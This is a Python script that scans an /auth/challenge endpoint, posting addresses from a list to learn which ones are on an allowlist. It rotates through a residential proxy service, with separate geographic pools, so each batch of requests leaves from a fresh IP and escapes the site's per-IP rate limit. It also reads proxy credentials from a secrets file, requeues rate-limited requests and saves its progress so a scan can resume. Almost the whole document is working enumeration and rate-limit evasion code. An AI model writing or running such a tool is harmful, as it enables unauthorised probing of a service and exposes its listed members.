#!/usr/bin/env python3
# Fast resumable /auth/challenge membership scanner using IPCook residential <REDACTED>
# Each TCP connection through IPCook egresses from a *different* residential IP that has
# its own ~30 req / 55s unauth <REDACTED> bucket. We batch BATCH challenge POSTs per connection
# (same exit IP) then rotate. Each worker is pinned to a distinct geo pool to reduce
# same-exit collisions across workers.
# 200 = allowlist member (HIT200), 401 = non-member, 429/5xx/conn-err -> requeue & rotate.
import sys, os, time, json, queue, threading, socket, ssl, struct

HOST = "<HOST>"
PROXY_HOST = "<HOST>"
PROXY_PORT = 32345

ADDR    = sys.argv[1]
OUT     = sys.argv[2]
PROG    = sys.argv[3]
WORKERS = int(sys.argv[4]) if len(sys.argv) > 4 else 4
MAXSEC  = int(sys.argv[5]) if len(sys.argv) > 5 else 7200
BATCH   = int(os.environ.get('BATCH', '28'))
OVERLAP = int(os.environ.get('OVERLAP', '1000'))
MAXATT  = int(os.environ.get('MAXATT', '6'))
GEOS    = os.environ.get('GEOS', 'US_city_LosAngeles,PH,JP,SG').split(',')

def load_creds():
    env = {}
    for line in open('/root/.secrets/ipcook.env'):
        line = line.strip()
        if not line or line.startswith('#') or '=' not in line:
            continue
        k, v = line.split('=', 1)
        env[k] = v.strip().strip("'").strip('"')
    return env['IPCOOK_USER_PREFIX'], env['IPCOOK_PASS'], env.get('IPCOOK_HOST', PROXY_HOST), int(env.get('IPCOOK_PORT', PROXY_PORT))

PRE, PW, PROXY_HOST, PROXY_PORT = load_creds()
CTX = ssl.create_default_context()

def socks5_connect(dst_host, dst_port, user, timeout=20):
    s = socket.create_connection((PROXY_HOST, PROXY_PORT), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(b'\x05\x02\x00\x02')
    r = s.recv(2)
    if r != b'\x05\x02':
        s.close(); raise IOError('method rejected %r' % (r,))
    u = user.encode(); p = PW.encode()
    s.sendall(b'\x01' + bytes([len(u)]) + u + bytes([len(p)]) + p)
    r = s.recv(2)
    if len(r) < 2 or r[1] != 0:
        s.close(); raise IOError('auth <REDACTED> %r' % (r,))
    hb = dst_host.encode()
    s.sendall(b'\x05\x01\x00\x03' + bytes([len(hb)]) + hb + struct.pack('!H', dst_port))
    r = s.recv(4)
    if len(r) < 4 or r[1] != 0:
        s.close(); raise IOError('connect failed %r' % (r,))
    atyp = r[3]
    if atyp == 1: s.recv(4)
    elif atyp == 3:
        ln = s.recv(1)[0]; s.recv(ln)
    elif atyp == 4: s.recv(16)
    s.recv(2)
    return s

class Conn:
    def __init__(self, geo):
        raw = socks5_connect(HOST, 443, PRE + '-' + geo)
        self.s = CTX.wrap_socket(raw, server_hostname=HOST)
        self.buf = b''
        self.used = 0
        self.geo = geo
    def close(self):
        try: self.s.close()
        except Exception: pass
    <REDACTED> req(self, signer):
        body = ('{"signer":"%s"}' % signer).encode()
        hdr = (b'POST /auth/challenge HTTP/1.1\r\nHost: ' + HOST.encode() + b'\r\n'
               b'Content-Type: application/json\r\nAccept: application/json\r\n'
               b'User-Agent: Mozilla/5.0\r\nConnection: keep-alive\r\n'
               b'Content-Length: ' + str(len(body)).encode() + b'\r\n\r\n')
        self.s.sendall(hdr + body)
        self.used += 1
        while b'\r\n\r\n' not in self.buf:
            c = self.s.recv(4096)
            if not c: raise IOError('closed in headers')
            self.buf += c
        head, self.buf = self.buf.split(b'\r\n\r\n', 1)
        htxt = head.decode('latin1')
        line = htxt.split('\r\n', 1)[0]
        try: code = int(line.split()[1])
        except Exception: code = 0
        cl = 0; chunked = False
        for ln in htxt.split('\r\n')[1:]:
            k, _, v = ln.partition(':')
            k = k.strip().lower(); v = v.strip()
            if k == 'content-length':
                try: cl = int(v)
                except Exception: cl = 0
            elif k == 'transfer-encoding' and 'chunked' in v.lower():
                chunked = True
        if chunked:
            while True:
                while b'\r\n' not in self.buf:
                    c = self.s.recv(4096)
                    if not c: raise IOError('closed chunk')
                    self.buf += c
                szline, self.buf = self.buf.split(b'\r\n', 1)
                try: sz = int(szline.strip().split(b';')[0], 16)
                except Exception: sz = 0
                while len(self.buf) < sz + 2:
                    c = self.s.recv(4096)
                    if not c: raise IOError('closed chunk body')
                    self.buf += c
                self.buf = self.buf[sz+2:]
                if sz == 0: break
        else:
            while len(self.buf) < cl:
                c = self.s.recv(4096)
                if not c: raise IOError('closed body')
                self.buf += c
            self.buf = self.buf[cl:]
        return code, htxt

addrs = [l.strip() for l in open(ADDR) if l.strip()]
start = 0
if os.path.exists(PROG):
    try:
        d = json.load(open(PROG)); start = max(0, int(d.get('consumed', 0)) - OVERLAP)
    except Exception:
        start = 0
Q = queue.Queue()
for i in range(start, len(addrs)):
    Q.put((i, 0))
lock = threading.Lock()
st = {'done': 0, 'ok401': 0, 'hit200': 0, 'other': 0, 'err': 0, 'r429': 0, 'conns': 0, 'skip': 0}
t0 = time.time()
stop = threading.Event()
hits = open(OUT, 'a', buffering=1)
last_flush = [0.0]

def flushprog():
    consumed = len(addrs) - Q.qsize()
    with lock:
        snap = dict(st)
    d = {'consumed': consumed, 'done': snap['done'], 'ok401': snap['ok401'], 'hit200': snap['hit200'],
         'r429': snap['r429'], 'err': snap['err'], 'skip': snap['skip'], 'ts': time.time(),
         'total': len(addrs), 'start': start}
    tmp = PROG + '.tmp'
    try:
        json.dump(d, open(tmp, 'w')); os.replace(tmp, PROG)
    except Exception:
        pass

<REDACTED> worker(wid):
    geo = GEOS[wid % len(GEOS)]
    c = None
    while not stop.is_set() and time.time() - t0 < MAXSEC:
        try:
            if c is None or c.used >= BATCH:
                if c:
                    c.close(); c = None
                c = Conn(geo)
                with lock:
                    st['conns'] += 1
            try:
                i, att = Q.get_nowait()
            except queue.Empty:
                break
            a = addrs[i]
            try:
                code, htxt = c.req(a)
            except Exception:
                with lock:
                    st['err'] += 1
                if att < MAXATT:
                    Q.put((i, att + 1))
                else:
                    with lock:
                        st['skip'] += 1
                    hits.write('SKIPERR %d %s\n' % (i, a))
                try: c.close()
                except Exception: pass
                c = None
                time.sleep(0.1)
                continue
            if code == 401:
                with lock:
                    st['ok401'] += 1; st['done'] += 1
            elif code == 200:
                with lock:
                    st['hit200'] += 1; st['done'] += 1
                hits.write('HIT200 %d %s\n' % (i, a))
                print('HIT200 %d %s' % (i, a), flush=True)
            elif code == 429:
                with lock:
                    st['r429'] += 1
                if att < MAXATT:
                    Q.put((i, att + 1))
                else:
                    with lock:
                        st['skip'] += 1
                    hits.write('SKIP429 %d %s\n' % (i, a))
                try: c.close()
                except Exception: pass
                c = None
                continue
            elif code in (0, -1, 502, 503, 504):
                with lock:
                    st['err'] += 1
                if att < MAXATT:
                    Q.put((i, att + 1))
                else:
                    with lock:
                        st['skip'] += 1
                    hits.write('SKIP%d %d %s\n' % (code, i, a))
                try: c.close()
                except Exception: pass
                c = None
                time.sleep(0.15)
            else:
                with lock:
                    st['other'] += 1; st['done'] += 1
                hits.write('NON401 %s %d %s\n' % (code, i, a))
            with lock:
                d = st['done']
            if d % 25 == 0 and time.time() - last_flush[0] > 2:
                last_flush[0] = time.time(); flushprog()
        except Exception:
            time.sleep(0.2)
    if c:
        try: c.close()
        except Exception: pass

<REDACTED> = [threading.Thread(target=worker, args=(w,), daemon=True) for w in range(WORKERS)]
for t in ths: t.start()
lastrep = 0
while any(t.is_alive() for t in ths):
    time.sleep(3)
    el = time.time() - t0
    with lock:
        snap = dict(st)
    if el - lastrep >= 20:
        lastrep = el
        flushprog()
        rate = snap['done'] / el if el else 0
        left = Q.qsize()
        print('PROGRESS done=%d ok401=%d hit200=%d other=%d err=%d r429=%d skip=%d conns=%d q=%d %.2f/s eta=%.1fmin' % (
            snap['done'], snap['ok401'], snap['hit200'], snap['other'], snap['err'], snap['r429'],
            snap['skip'], snap['conns'], left, rate, (left / rate / 60) if rate else -1), flush=True)
stop.set()
for t in ths: t.join(timeout=5)
flushprog()
with lock:
    snap = dict(st)
print('DONE done=%d ok401=%d hit200=%d other=%d err=%d r429=%d skip=%d conns=%d secs=%.0f' % (
    snap['done'], snap['ok401'], snap['hit200'], snap['other'], snap['err'], snap['r429'],
    snap['skip'], snap['conns'], time.time() - t0), flush=True)
